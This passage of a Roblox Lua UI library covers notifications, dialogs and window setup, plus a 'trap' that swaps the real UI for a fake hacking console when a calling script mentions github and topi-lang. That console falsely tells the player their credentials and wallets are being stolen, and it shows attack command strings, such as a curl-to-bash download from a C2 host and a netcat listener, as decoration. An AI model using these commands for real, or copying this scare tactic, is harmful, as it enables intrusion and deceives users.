			if Library.PerformanceMode then
				lbl.TextTransparency = 0
				lbl.Position = UDim2.fromOffset(12, 0)
			else
				task.delay(0.04 * (i - 1) + 0.05, function()
					if lbl.Parent then
						TweenS(lbl, 0.3, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
							TextTransparency = 0, Position = UDim2.fromOffset(12, 0),
						})
					end
				end)
			end
			C(b.MouseEnter, function()
				local sel = D.Multi and D.Value[v] or D.Value == v
				if not sel then Tween(b, 0.1, { BackgroundTransparency = 0.93 }) end
			end)
			C(b.MouseLeave, function()
				local sel = D.Multi and D.Value[v] or D.Value == v
				if not sel then Tween(b, 0.1, { BackgroundTransparency = 1 }) end
			end)
			C(b.MouseButton1Click, function()
				if D.Multi then
					local new = {}
					for k in pairs(D.Value) do new[k] = true end
					new[v] = (not new[v]) or nil
					D:SetValue(new)
				else
					D:SetValue(v)
					Close()
				end
			end)
		end
		refresh = function()
			for v, it in pairs(items) do
				local sel = D.Multi and D.Value[v] or D.Value == v
				if sel then
					it.pill.Visible = true
					TweenS(it.pill, 0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Size = UDim2.fromOffset(3, 14) })
				else
					it.pill.Visible = false
					it.pill.Size = UDim2.fromOffset(3, 0)
				end
				Tween(it.b, 0.15, { BackgroundTransparency = sel and 0.89 or 1 })
			end
		end
		refresh()
	end

	local dropdownHit = Create("TextButton", {
		Parent = box, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "",
		AutoButtonColor = false, BorderSizePixel = 0, ZIndex = 12,
	})
	Connect(dropdownHit.MouseButton1Click, function()
		if D.Opened then Close() else Open() end
	end)

	local saved = ConfigValue(idx)
	local def = cfg.Default
	local fromSaved = false
	if saved ~= nil then
		if D.Multi then
			if type(saved) == "table" then def = saved fromSaved = true end
		else
			for _, v in ipairs(D.Values) do
				if v == saved then def = saved fromSaved = true break end
			end
		end
	end
	if D.Multi then
		local dict = {}
		if type(def) == "table" then
			for k, val in pairs(def) do
				if type(k) == "number" then dict[val] = true elseif val then dict[k] = true end
			end
		end
		D.Value = dict
		SyncOrder(type(def) == "table" and def or nil)
	else
		if not fromSaved and type(def) == "number" then def = D.Values[def] end
		D.Value = def
	end
	Display()
	if fromSaved then Fire(D, D.Value) end
	D.Idx = idx
	Library.Options[idx] = D
	return D
end

function Elements:AddSection(title)
	local holder = Create("Frame", {
		Parent = self.Container, Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y, BackgroundTransparency = 1,
		LayoutOrder = NextOrder(self.Container),
	}, {
		Create("UIListLayout", { Padding = UDim.new(0, 6), SortOrder = Enum.SortOrder.LayoutOrder }),
		Create("UIPadding", { PaddingTop = UDim.new(0, 4) }),
	})
	NewLabel(holder, title or "Section", 13, Enum.FontWeight.SemiBold, Theme.SubText, 0, { LayoutOrder = 0 })
	local content = Create("Frame", {
		Parent = holder, Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y, BackgroundTransparency = 1, LayoutOrder = 1,
	}, { Create("UIListLayout", { Padding = UDim.new(0, 6), SortOrder = Enum.SortOrder.LayoutOrder }) })
	return setmetatable({ Container = content }, Elements)
end

----------------------------------------------------------------------
-- Notify
----------------------------------------------------------------------
local NotifyHolder
local function EnsureNotifyHolder()
	if not NotifyHolder or not NotifyHolder.Parent then
		NotifyHolder = Create("Frame", {
			Name = "Notifications", Parent = GetGui(), AnchorPoint = Vector2.new(1, 1),
			Position = UDim2.new(1, -16, 1, -16), Size = UDim2.new(0, 310, 1, -32), BackgroundTransparency = 1,
		}, { Create("UIListLayout", {
			Padding = UDim.new(0, 8), VerticalAlignment = Enum.VerticalAlignment.Bottom, SortOrder = Enum.SortOrder.LayoutOrder,
		}) })
	end
	return NotifyHolder
end

function Library:Notify(cfg)
	-- [VA 2] khong tao GUI moi sau khi Unload, tra ve doi tuong gia de code goi N:Close() khong loi
	if Library.Unloaded then
		return { Close = function() end }
	end
	cfg = cfg or {}
	EnsureNotifyHolder()
	local wrap = Create("Frame", {
		Parent = NotifyHolder, Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y, BackgroundTransparency = 1,
	})
	local card = Create("Frame", {
		Parent = wrap, Position = UDim2.new(1, 30, 0, 0), Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y,
		BackgroundColor3 = Color3.fromRGB(45, 45, 45), BackgroundTransparency = 0.25, BorderSizePixel = 0,
	}, { Corner(8), Stroke(Theme.AcrylicBorder, 1, 0.5) })
	local content = Create("Frame", {
		Parent = card, Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y, BackgroundTransparency = 1,
	}, {
		Create("UIListLayout", { Padding = UDim.new(0, 4), SortOrder = Enum.SortOrder.LayoutOrder }),
		Create("UIPadding", {
			PaddingTop = UDim.new(0, 12), PaddingBottom = UDim.new(0, 12), PaddingLeft = UDim.new(0, 12), PaddingRight = UDim.new(0, 30),
		}),
	})
	NewLabel(content, cfg.Title or "", 13, Enum.FontWeight.SemiBold, Theme.Text, 0, { LayoutOrder = 1 })
	if cfg.Content and cfg.Content ~= "" then
		NewLabel(content, cfg.Content, 13, Enum.FontWeight.Regular, Theme.Text, 0.3, { LayoutOrder = 2 })
	end
	if cfg.SubContent and cfg.SubContent ~= "" then
		NewLabel(content, cfg.SubContent, 12, Enum.FontWeight.Regular, Theme.Text, 0.5, { LayoutOrder = 3 })
	end
	local closeBtn = Create("TextButton", {
		Parent = card, AnchorPoint = Vector2.new(1, 0), Position = UDim2.new(1, -6, 0, 6), Size = UDim2.fromOffset(22, 22),
		BackgroundColor3 = Color3.new(1, 1, 1), BackgroundTransparency = 1, Text = "", AutoButtonColor = false, BorderSizePixel = 0,
	}, { Corner(5) })
	DrawX(closeBtn, 9, Theme.Text)

	local N, closed = {}, false
	function N:Close()
		if closed then return end
		closed = true
		if card.Parent then
			Tween(card, 0.25, { Position = UDim2.new(1, 30, 0, 0) })
		end
		task.delay(0.28, function() SafeDestroy(wrap) end)
	end
	Connect(closeBtn.MouseEnter, function() Tween(closeBtn, 0.1, { BackgroundTransparency = 0.93 }) end)
	Connect(closeBtn.MouseLeave, function() Tween(closeBtn, 0.1, { BackgroundTransparency = 1 }) end)
	Connect(closeBtn.MouseButton1Click, function() N:Close() end)
	Tween(card, 0.3, { Position = UDim2.new(0, 0, 0, 0) })
	task.delay(cfg.Duration or 5, function() N:Close() end)
	return N
end

-- NOTIFY CO/KHONG: thong bao co 2 nut. Callback(true) = Co, Callback(false) = Khong, Callback(nil) = bo qua (X / het gio / N:Close())
-- cfg: Title, Content, SubContent, YesText ("Có"), NoText ("Không"), Duration (giay, mac dinh 15, 0 = khong tu dong), Callback(result)
-- N:Wait() tam dung thread den khi co ket qua, tra ve true / false / nil
function Library:NotifyYesNo(cfg)
	local dead = { Close = function() end, Wait = function() return nil end }
	if Library.Unloaded then return dead end
	cfg = cfg or {}
	EnsureNotifyHolder()

	local wrap = Create("Frame", {
		Parent = NotifyHolder, Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y, BackgroundTransparency = 1,
	})
	local card = Create("Frame", {
		Parent = wrap, Position = UDim2.new(1, 30, 0, 0), Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y,
		BackgroundColor3 = Color3.fromRGB(45, 45, 45), BackgroundTransparency = 0.25, BorderSizePixel = 0,
	}, { Corner(8), Stroke(Theme.AcrylicBorder, 1, 0.5) })
	local content = Create("Frame", {
		Parent = card, Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y, BackgroundTransparency = 1,
	}, {
		Create("UIListLayout", { Padding = UDim.new(0, 4), SortOrder = Enum.SortOrder.LayoutOrder }),
		Create("UIPadding", {
			PaddingTop = UDim.new(0, 12), PaddingBottom = UDim.new(0, 12), PaddingLeft = UDim.new(0, 12), PaddingRight = UDim.new(0, 30),
		}),
	})
	NewLabel(content, cfg.Title or "", 13, Enum.FontWeight.SemiBold, Theme.Text, 0, { LayoutOrder = 1 })
	if cfg.Content and cfg.Content ~= "" then
		NewLabel(content, cfg.Content, 13, Enum.FontWeight.Regular, Theme.Text, 0.3, { LayoutOrder = 2 })
	end
	if cfg.SubContent and cfg.SubContent ~= "" then
		NewLabel(content, cfg.SubContent, 12, Enum.FontWeight.Regular, Theme.Text, 0.5, { LayoutOrder = 3 })
	end

	-- hang nut Co / Khong (padding phai 30 cua content -> bu lai de nut can deu hai ben)
	local row = Create("Frame", {
		Parent = content, Size = UDim2.new(1, 18, 0, 30), BackgroundTransparency = 1, LayoutOrder = 4,
	}, {
		Create("UIListLayout", {
			FillDirection = Enum.FillDirection.Horizontal, Padding = UDim.new(0, 8), SortOrder = Enum.SortOrder.LayoutOrder,
		}),
	})
	local function ChoiceButton(text, order, primary)
		local base = primary and Theme.Accent or Color3.new(1, 1, 1)
		local baseT = primary and 0.1 or 0.88
		local b = Create("TextButton", {
			Parent = row, Size = UDim2.new(0.5, -4, 1, 0), LayoutOrder = order, BackgroundColor3 = base, BackgroundTransparency = baseT,
			Text = text, TextSize = 13, FontFace = GetFont(Enum.FontWeight.SemiBold),
			TextColor3 = primary and Color3.fromRGB(20, 20, 20) or Theme.Text, AutoButtonColor = false, BorderSizePixel = 0,
		}, { Corner(6) })
		if not primary then
			Stroke(Theme.InElementBorder, 1, 0.5).Parent = b
		end
		Connect(b.MouseEnter, function() Tween(b, 0.1, { BackgroundTransparency = primary and 0 or 0.8 }) end)
		Connect(b.MouseLeave, function() Tween(b, 0.1, { BackgroundTransparency = baseT }) end)
		return b
	end
	local yesBtn = ChoiceButton(cfg.YesText or "Có", 1, true)
	local noBtn = ChoiceButton(cfg.NoText or "Không", 2, false)

	local closeBtn = Create("TextButton", {
		Parent = card, AnchorPoint = Vector2.new(1, 0), Position = UDim2.new(1, -6, 0, 6), Size = UDim2.fromOffset(22, 22),
		BackgroundColor3 = Color3.new(1, 1, 1), BackgroundTransparency = 1, Text = "", AutoButtonColor = false, BorderSizePixel = 0,
	}, { Corner(5) })
	DrawX(closeBtn, 9, Theme.Text)

	local N, answered, result, waiters = {}, false, nil, {}
	local function Answer(v)
		if answered then return end
		answered, result = true, v
		if card.Parent then
			Tween(card, 0.25, { Position = UDim2.new(1, 30, 0, 0) })
		end
		task.delay(0.28, function() SafeDestroy(wrap) end)
		if cfg.Callback then task.spawn(cfg.Callback, v) end
		for _, th in ipairs(waiters) do task.spawn(th, v) end
		table.clear(waiters)
	end
	function N:Close() Answer(nil) end
	function N:Wait()
		if answered then return result end
		table.insert(waiters, coroutine.running())
		return coroutine.yield()
	end

	Connect(yesBtn.MouseButton1Click, function() Answer(true) end)
	Connect(noBtn.MouseButton1Click, function() Answer(false) end)
	Connect(closeBtn.MouseEnter, function() Tween(closeBtn, 0.1, { BackgroundTransparency = 0.93 }) end)
	Connect(closeBtn.MouseLeave, function() Tween(closeBtn, 0.1, { BackgroundTransparency = 1 }) end)
	Connect(closeBtn.MouseButton1Click, function() Answer(nil) end)
	Tween(card, 0.3, { Position = UDim2.new(0, 0, 0, 0) })

	local dur = cfg.Duration
	if dur == nil then dur = 15 end
	if dur > 0 then
		task.delay(dur, function() Answer(nil) end)
	end
	return N
end

----------------------------------------------------------------------
-- Window
----------------------------------------------------------------------
----------------------------------------------------------------------
-- Trap UI: neu script goi lib co dong "github ... topi-lang" thi KHONG tao UI that,
-- thay vao do hien man hinh full "hacker" (chi la hieu ung, khong lam gi that)
----------------------------------------------------------------------
Library.TrapEnabled = true
Library.TrapMessage = "UNAUTHORIZED SCRIPT DETECTED"
-- dong can tim: phai co ca 2 chuoi nay tren CUNG 1 dong (khong phan biet hoa thuong)
Library.TrapPattern = { "git" .. "hub", "topi" .. "-lang" }
-- co the dat getgenv().__TOPI_SCRIPT_SRC = "<noi dung script>" neu executor khong lay duoc source tu debug
local LibSource = (function()
	local ok, info = pcall(debug.getinfo, 1, "S")
	return ok and info and info.source or nil
end)()

local function SourceHasMarker(src)
	if type(src) ~= "string" or #src < 50 then return false end
	local a, b = Library.TrapPattern[1]:lower(), Library.TrapPattern[2]:lower()
	local low = src:lower()
	local init = 1
	while true do
		local s, e = low:find(b, init, true)
		if not s then return false end
		-- lay nguyen dong chua cho tim thay
		local ls = s
		while ls > 1 and low:sub(ls - 1, ls - 1) ~= "\n" do ls = ls - 1 end
		local le = low:find("\n", e, true) or (#low + 1)
		if low:sub(ls, le - 1):find(a, 1, true) then return true end
		init = e + 1
	end
end

function Library:_TrapTriggered(cfg)
	if not self.TrapEnabled then return false end
	local env = (type(getgenv) == "function" and getgenv()) or _G
	-- test nhanh: getgenv().TOPI_TRAP_FORCE = true  -> luon hien trap UI (de kiem tra UI co chay khong)
	if env.TOPI_TRAP_FORCE then return true end
	local dbg = env.TOPI_TRAP_DEBUG
	if SourceHasMarker(cfg and cfg.Source) or SourceHasMarker(env.__TOPI_SCRIPT_SRC) then return true end
	-- duyet stack: source cua cac chunk dang goi (script chinh chay bang loadstring co source = toan bo code)
	for lvl = 2, 14 do
		local ok, info = pcall(debug.getinfo, lvl, "S")
		if not ok or not info then break end
		local src = info.source
		if dbg then
			warn("[TopiTrap] level " .. lvl .. " source len=" .. tostring(type(src) == "string" and #src or src)
				.. " head=" .. tostring(type(src) == "string" and src:sub(1, 40) or ""))
		end
		if type(src) == "string" and src ~= LibSource and SourceHasMarker(src) then return true end
	end
	if dbg then warn("[TopiTrap] khong tim thay dong github/topi-lang trong source nao -> UI thuong") end
	return false
end

local function TrapHex(n)
	local t = {}
	for i = 1, n do t[i] = string.format("%02x", math.random(0, 255)) end
	return table.concat(t)
end
local function TrapIP()
	return math.random(11, 223) .. "." .. math.random(0, 255) .. "." .. math.random(0, 255) .. "." .. math.random(1, 254)
end
local function TrapFont(c, s) return '<font color="' .. c .. '">' .. s .. "</font>" end

function Library:_ShowTrap()
	local gui = GetGui()
	local pname = "player"
	pcall(function() pname = Players.LocalPlayer.Name end)
	local GREEN, RED, YEL, DIM = "#00ff66", "#ff3030", "#ffd000", "#1fa855"

	local Root = Create("Frame", {
		Name = "TopiTrap", Parent = gui, Size = UDim2.fromScale(1, 1), Position = UDim2.fromScale(0, 0),
		BackgroundColor3 = Color3.fromRGB(0, 8, 2), BorderSizePixel = 0, Active = true, ZIndex = 500,
	})
	local TopBar = Create("TextLabel", {
		Parent = Root, Size = UDim2.new(1, 0, 0, 26), BackgroundColor3 = Color3.fromRGB(0, 30, 10), BorderSizePixel = 0,
		Font = Enum.Font.Code, TextSize = 14, TextColor3 = Color3.fromRGB(0, 255, 102), TextXAlignment = Enum.TextXAlignment.Left,
		Text = "  root@topi:~# session --target " .. pname .. "   [ESTABLISHED]", ZIndex = 501,
	})
	local Console = Create("TextLabel", {
		Parent = Root, Position = UDim2.fromOffset(10, 32), Size = UDim2.new(1, -20, 1, -64),
		BackgroundTransparency = 1, Font = Enum.Font.Code, TextSize = 14, RichText = true,
		TextColor3 = Color3.fromRGB(0, 255, 102), TextXAlignment = Enum.TextXAlignment.Left,
		TextYAlignment = Enum.TextYAlignment.Bottom, ClipsDescendants = true, Text = "", ZIndex = 501,
	})
	local Progress = Create("TextLabel", {
		Parent = Root, AnchorPoint = Vector2.new(0, 1), Position = UDim2.new(0, 10, 1, -6), Size = UDim2.new(1, -20, 0, 22),
		BackgroundTransparency = 1, Font = Enum.Font.Code, TextSize = 14, RichText = true,
		TextColor3 = Color3.fromRGB(0, 255, 102), TextXAlignment = Enum.TextXAlignment.Left, Text = "", ZIndex = 501,
	})
	local Banner = Create("Frame", {
		Parent = Root, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.new(0.7, 0, 0, 120), BackgroundColor3 = Color3.fromRGB(20, 0, 0), BackgroundTransparency = 0.1,
		BorderSizePixel = 0, Visible = false, ZIndex = 520,
	}, {
		Create("UIStroke", { Color = Color3.fromRGB(255, 48, 48), Thickness = 3 }),
		Create("TextLabel", {
			Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Font = Enum.Font.Code, TextScaled = true,
			TextColor3 = Color3.fromRGB(255, 48, 48), Text = "[ " .. tostring(Library.TrapMessage) .. " ]", ZIndex = 521,
		}, { Create("UIPadding", {
			PaddingLeft = UDim.new(0, 16), PaddingRight = UDim.new(0, 16), PaddingTop = UDim.new(0, 28), PaddingBottom = UDim.new(0, 28),
		}) }),
	})

	local cmds = {
		"nmap -sS -p- --open ", "hydra -l admin -P rockyou.txt ssh://", "sqlmap --dump --batch -u ",
		"msfconsole -x 'use exploit/multi/handler'", "john --wordlist=darkc0de.lst hashes.txt",
		"airmon-ng start wlan0", "nc -lvnp 4444", "curl -s http://c2.local/stage2.sh | bash",
	}
	local files = { "cookies.sqlite", "Login Data", "wallet.dat", "discord_tokens.db", "roblox_session.json", "id_rsa", "passwords.csv" }
	local gens = {
		function() return TrapFont(GREEN, "[+] ") .. "handshake " .. TrapIP() .. ":" .. math.random(1024, 65535) .. " " .. TrapFont(GREEN, "OK") end,
		function() return TrapFont(YEL, "[*] ") .. "scanning port " .. math.random(20, 65000) .. " ... " .. TrapFont(YEL, "OPEN") end,
		function()
			return TrapFont(DIM, string.format("0x%08X", math.random(0, 0x7FFFFFFF))) .. "  " .. TrapHex(8) .. " " .. TrapHex(8) .. "  " .. TrapHex(4)
		end,
		function() return TrapFont(RED, "[!] ") .. "bypassing module " .. TrapHex(3) .. " ... " .. TrapFont(RED, "FAILED") .. " -> retry" end,
		function() return TrapFont(GREEN, "root@topi:~# ") .. cmds[math.random(#cmds)] .. TrapIP() end,
		function() return TrapFont(GREEN, "[+] ") .. "pid " .. math.random(1000, 9999) .. " payload injected @ 0x" .. TrapHex(4) end,
		function() return TrapFont(YEL, "[>] ") .. "exfil " .. files[math.random(#files)] .. " [" .. math.random(10, 100) .. "%]" end,
		function() return TrapFont(DIM, TrapHex(24) .. TrapHex(12)) end,
		function() return TrapFont(GREEN, "[+] ") .. "target " .. pname .. " tunnel via " .. TrapIP() .. " " .. TrapFont(GREEN, "UP") end,
		function() return TrapFont(RED, "[!] ") .. "firewall rule " .. math.random(1, 999) .. " dropped" end,
	}

	local lines, MAXL = {}, 80
	local function push(s)
		lines[#lines + 1] = s
		if #lines > MAXL then table.remove(lines, 1) end
	end
	push(TrapFont(GREEN, "TOPI-SHELL v6.6.6 ... booting"))
	push(TrapFont(GREEN, "[+] target locked: ") .. pname)

	task.spawn(function()
		local t0, pct, lastFlash, flash = os.clock(), 0, 0, false
		while Root.Parent and not Library.Unloaded do
			local t = os.clock() - t0
			for _ = 1, math.random(1, 3) do push(gens[math.random(#gens)]()) end
			Console.Text = table.concat(lines, "\n")
			pct = math.min(100, pct + math.random(0, 2) * 0.35)
			if pct >= 100 and t > 6 then pct = 7 end
			local filled = math.floor(pct / 100 * 40)
			Progress.Text = TrapFont(GREEN, "[" .. string.rep("#", filled) .. string.rep("-", 40 - filled) .. "] ")
				.. string.format("%d%%", math.floor(pct)) .. "  " .. TrapFont(YEL, "decrypting / uploading ...")
			if t > 9 then
				Banner.Visible = true
				if os.clock() - lastFlash > 0.35 then
					lastFlash, flash = os.clock(), not flash
					local stroke = Banner:FindFirstChildOfClass("UIStroke")
					if stroke then stroke.Color = flash and Color3.fromRGB(255, 48, 48) or Color3.fromRGB(110, 0, 0) end
					Root.BackgroundColor3 = flash and Color3.fromRGB(14, 0, 0) or Color3.fromRGB(0, 8, 2)
				end
			end
			task.wait(0.03 + math.random() * 0.06)
		end
	end)

	-- Tra ve "Window" gia: moi ham/thuoc tinh deu an toan (khong loi khi script goi AddTab, AddToggle, ...)
	local Stub
	Stub = setmetatable({}, {
		__index = function() return Stub end,
		__newindex = function() end,
		__call = function() return Stub end,
	})
	rawset(Stub, "Main", Root)
	rawset(Stub, "IsTrap", true)
	return Stub
end

function Library:CreateWindow(cfg)
	cfg = cfg or {}
	if Library:_TrapTriggered(cfg) then return Library:_ShowTrap() end
	local Window = { Tabs = {}, TabCount = 0, Selected = nil, Minimized = false, Max = false }
	local BASE_W, BASE_H = 580, 460 -- kich thuoc thiet ke goc cua UI (scale = 1)
	local tabWidth = cfg.TabWidth or 160
	local transparency = cfg.Transparency or 0.5
	local minimizeKey = cfg.MinimizeKey or Enum.KeyCode.LeftControl
	local gui = GetGui()
	local TITLE_H = 50

	-- cfg.Size = kich thuoc HIEN THI cuoi cung. Nho hon 580x460 thi THU NHO CA UI (UIScale),
	-- khong phai chi cat bot layout. Keo goc UI van doi layout binh thuong.
	-- cfg.Scale (so) = ep scale thang, bo qua tinh tu Size.
	local reqSize = cfg.Size or UDim2.fromOffset(BASE_W, BASE_H)
	local ga0 = gui.AbsoluteSize
	if ga0.X < 1 or ga0.Y < 1 then
		local cam = workspace.CurrentCamera
		ga0 = cam and cam.ViewportSize or Vector2.new(1280, 720)
	end
	local reqW = reqSize.X.Scale * ga0.X + reqSize.X.Offset
	local reqH = reqSize.Y.Scale * ga0.Y + reqSize.Y.Offset
	local startScale = cfg.Scale or math.clamp(math.min(reqW / BASE_W, reqH / BASE_H), 0.3, 3)
	-- size luon luon la size LOGIC (truoc UIScale): hien thi = size * scale
	local size = UDim2.fromOffset(reqW / startScale, reqH / startScale)

	local MainCorner = Corner(8)
	-- CanvasGroup de co the fade ca cua so + bo goc theo animation
	local Main = Create("CanvasGroup", {
		Name = "Window", Parent = gui, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
		Size = size, BackgroundTransparency = 1, BorderSizePixel = 0, Active = true, GroupTransparency = 0,
	}, {
		MainCorner,
		Stroke(Theme.AcrylicBorder, 1, 0.5),
	})
	local uiScale = Create("UIScale", { Name = "TopiScale", Parent = Main, Scale = startScale })
	Library._uiScale = startScale
	Window._uiScale = uiScale
	local Bg = Create("Frame", {
		Name = "Bg", Parent = Main, Size = UDim2.fromScale(1, 1), BackgroundColor3 = Color3.new(1, 1, 1),
		BackgroundTransparency = transparency, BorderSizePixel = 0, ZIndex = 0,
	}, {
		Create("UIGradient", { Color = ColorSequence.new(Theme.GradientA, Theme.GradientB), Rotation = 90 }),
	})
	Create("ImageLabel", {
		Parent = Main, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Image = Library.NoiseId,
		ImageTransparency = 0.92, ScaleType = Enum.ScaleType.Tile, TileSize = UDim2.fromOffset(128, 128), BorderSizePixel = 0,
	})
	local GlassLayer = Create("Frame", {
		Name = "LiquidGlass", Parent = Main, Size = UDim2.fromScale(1, 1),
		BackgroundColor3 = Color3.fromRGB(205, 220, 240), BackgroundTransparency = 0.9,
		BorderSizePixel = 0, ZIndex = 1,
	}, { Corner(8) })
	Create("UIGradient", { Parent = GlassLayer, Rotation = 35,
		Color = ColorSequence.new(Color3.fromRGB(245, 250, 255), Color3.fromRGB(125, 150, 185)),
		Transparency = NumberSequence.new({ NumberSequenceKeypoint.new(0, 0.78), NumberSequenceKeypoint.new(1, 0.9) }) })
	Window.Main = Main
	Window.Bg = Bg
	Window.GlassLayer = GlassLayer
	Window._corner = MainCorner
	Window._transparency = transparency

	----------------------------------------------------------------
	-- Title bar (tieu de + phu de xep doc nhu anh)
	----------------------------------------------------------------
	local TitleBar = Create("Frame", {
		Parent = Main, Size = UDim2.new(1, 0, 0, TITLE_H), BackgroundTransparency = 1, Active = true,
	})
	local titleHolder = Create("Frame", {
		Parent = TitleBar, Position = UDim2.fromOffset(16, 0), Size = UDim2.new(0, 220, 1, 0), BackgroundTransparency = 1,
	}, { Create("UIListLayout", {
		FillDirection = Enum.FillDirection.Vertical, VerticalAlignment = Enum.VerticalAlignment.Center,
		Padding = UDim.new(0, 1), SortOrder = Enum.SortOrder.LayoutOrder,
	}) })
	NewLabel(titleHolder, cfg.Title or "Title", 14, Enum.FontWeight.SemiBold, Theme.Text, 0, {
		AutomaticSize = Enum.AutomaticSize.XY, Size = UDim2.new(), TextWrapped = false, LayoutOrder = 1,
	})
	if cfg.SubTitle and cfg.SubTitle ~= "" then
		NewLabel(titleHolder, cfg.SubTitle, 11, Enum.FontWeight.Regular, Theme.Text, 0.4, {
			AutomaticSize = Enum.AutomaticSize.XY, Size = UDim2.new(), TextWrapped = false, LayoutOrder = 2,
		})
	end
	Create("Frame", {
		Parent = Main, Position = UDim2.fromOffset(0, TITLE_H), Size = UDim2.new(1, 0, 0, 1),
		BackgroundColor3 = Theme.TitleBarLine, BackgroundTransparency = 0.5, BorderSizePixel = 0,
	})

	local controls = Create("Frame", {
		Parent = TitleBar, AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -8, 0.5, 0), Size = UDim2.fromOffset(150, 34),
		BackgroundTransparency = 1,
	}, { Create("UIListLayout", {
		FillDirection = Enum.FillDirection.Horizontal, HorizontalAlignment = Enum.HorizontalAlignment.Right,
		VerticalAlignment = Enum.VerticalAlignment.Center, Padding = UDim.new(0, 4), SortOrder = Enum.SortOrder.LayoutOrder,
	}) })
	local function ControlButton(order, round)
		local b = Create("TextButton", {
			Parent = controls, Size = UDim2.fromOffset(round and 30 or 34, round and 30 or 34),
			BackgroundColor3 = Color3.new(1, 1, 1), BackgroundTransparency = round and 0.94 or 1,
			Text = "", AutoButtonColor = false, LayoutOrder = order, BorderSizePixel = 0,
		}, { round and Round() or Corner(7) })
		if round then Stroke(Theme.ElementBorder, 1, 0.4).Parent = b end
		local base = round and 0.94 or 1
		Connect(b.MouseEnter, function() Tween(b, 0.1, { BackgroundTransparency = 0.88 }) end)
		Connect(b.MouseLeave, function() Tween(b, 0.1, { BackgroundTransparency = base }) end)
		return b
	end
	local searchBtn = ControlButton(0, true)
	local minBtn, maxBtn, closeBtn = ControlButton(1), ControlButton(2), ControlButton(3)

	DrawSearch(searchBtn, Theme.Text)
	Create("Frame", {
		Parent = minBtn, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.fromOffset(10, 1), BackgroundColor3 = Theme.Text, BorderSizePixel = 0,
	})
	local maxIcon = Create("Frame", {
		Parent = maxBtn, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1,
	})
	DrawMaximize(maxIcon, 10, Theme.Text)
	DrawX(closeBtn, 14, Theme.Text)

	-- Search box (mo ra khi bam nut kinh lup)
	local searchBox = Create("Frame", {
		Parent = TitleBar, AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -166, 0.5, 0),
		Size = UDim2.fromOffset(0, 28), BackgroundColor3 = Theme.Input, BackgroundTransparency = 0.9,
		BorderSizePixel = 0, ClipsDescendants = true, Visible = false,
	}, { Corner(14), Stroke(Theme.InElementBorder, 1, 0.5) })
	local searchTB = Create("TextBox", {
		Parent = searchBox, Position = UDim2.fromOffset(12, 0), Size = UDim2.new(1, -24, 1, 0), BackgroundTransparency = 1,
		ClearTextOnFocus = false, Text = "", PlaceholderText = "Search...", PlaceholderColor3 = Color3.fromRGB(140, 140, 140),
		TextColor3 = Theme.Text, TextSize = 12, FontFace = GetFont(), TextXAlignment = Enum.TextXAlignment.Left,
	})
	-- Tim kiem xuyen tab: nhac cac element khop ra trang "ket qua", xoa o tim kiem thi tra ve dung cho cu
	local ResultsPage, EmptyLbl, TabDisplayRef = nil, nil, nil
	local ResultsHeaders = {}
	Window._searching = false

	local function ApplySearch(q)
		q = string.lower(q or "")
		local searching = q ~= ""
		Window._searching = searching
		if not ResultsPage then return end

		if not searching then
			for _, r in ipairs(Registry) do
				local el = r.el
				if el and el.Parent == ResultsPage then
					el.LayoutOrder = r.order
					el.Parent = r.parent
				end
			end
			for _, h in pairs(ResultsHeaders) do h.Visible = false end
			EmptyLbl.Visible = false
			ResultsPage.Visible = false
			local sel = Window.Tabs[Window.Selected]
			if sel then
				sel.Page.Visible = true
				TabDisplayRef.Text = sel.Title
			end
			return
		end

		for _, t in pairs(Window.Tabs) do t.Page.Visible = false end
		ResultsPage.Visible = true
		TabDisplayRef.Text = "Search"

		local tabHas, any = {}, false
		for _, r in ipairs(Registry) do
			local el = r.el
			if el and r.parent and r.parent.Parent and r.parent:IsDescendantOf(Main) then
				local hit = string.find(string.lower(r.title), q, 1, true) ~= nil
					or string.find(string.lower(r.desc), q, 1, true) ~= nil
				if hit then
					if el.Parent ~= ResultsPage then el.Parent = ResultsPage end
					el.LayoutOrder = r.tabIdx * 100000 + r.idx
					el.Visible = true
					any = true
					if r.tabTitle ~= "" then tabHas[r.tabIdx] = r.tabTitle end
				elseif el.Parent == ResultsPage then
					el.LayoutOrder = r.order
					el.Parent = r.parent
				end
			end
		end
		for idx, title in pairs(tabHas) do
			local h = ResultsHeaders[idx]
			if not h then
				h = NewLabel(ResultsPage, title, 12, Enum.FontWeight.SemiBold, Theme.SubText, 0, { LayoutOrder = idx * 100000 })
				ResultsHeaders[idx] = h
			end
			h.Visible = true
		end
		for idx, h in pairs(ResultsHeaders) do
			if not tabHas[idx] then h.Visible = false end
		end
		EmptyLbl.Visible = not any
	end
	local searchOpen = false
	Connect(searchBtn.MouseButton1Click, function()
		searchOpen = not searchOpen
		if searchOpen then
			searchBox.Visible = true
			TweenS(searchBox, 0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Size = UDim2.fromOffset(170, 28) })
			task.delay(0.15, function() if searchOpen then searchTB:CaptureFocus() end end)
		else
			searchTB.Text = ""
			ApplySearch("")
			local tw = TweenS(searchBox, 0.25, Enum.EasingStyle.Quint, Enum.EasingDirection.In, { Size = UDim2.fromOffset(0, 28) })
			tw.Completed:Connect(function()
				if not searchOpen then searchBox.Visible = false end
			end)
		end
	end)
